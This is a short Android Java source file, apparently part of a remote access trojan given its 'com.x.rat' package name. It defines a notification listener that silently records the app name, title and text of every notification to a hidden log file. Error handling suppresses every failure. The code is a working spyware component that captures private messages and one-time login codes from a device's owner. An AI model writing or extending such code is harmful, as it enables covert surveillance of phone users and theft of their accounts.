package com.x.rat;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.io.File;
import java.io.FileWriter;
import java.text.SimpleDateFormat;
import java.util.Date;

public class NotifListener extends NotificationListenerService {

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            Notification n = sbn.getNotification();
            if (n == null) return;
            Bundle b = n.extras;
            if (b == null) return;
            CharSequence title = b.getCharSequence(Notification.EXTRA_TITLE);
            CharSequence text = b.getCharSequence(Notification.EXTRA_TEXT);
            if ((title == null || title.length() == 0) &&
                (text == null || text.length() == 0)) return;

            String line = new SimpleDateFormat("MM-dd HH:mm").format(new Date())
                + " | " + sbn.getPackageName()
                + " | " + (title == null ? "" : title.toString())
                + " — " + (text == null ? "" : text.toString())
                + "\n";
            append(line);
        } catch (Exception ignored) {}
    }

    private void append(String line) {
        try {
            File f = new File(getFilesDir(), "notifs.txt");
            if (f.exists() && f.length() > 500_000) {
                File old = new File(getFilesDir(), "notifs.old.txt");
                if (old.exists()) old.delete();
                f.renameTo(old);
            }
            FileWriter w = new FileWriter(f, true);
            w.write(line);
            w.close();
        } catch (Exception ignored) {}
    }
}
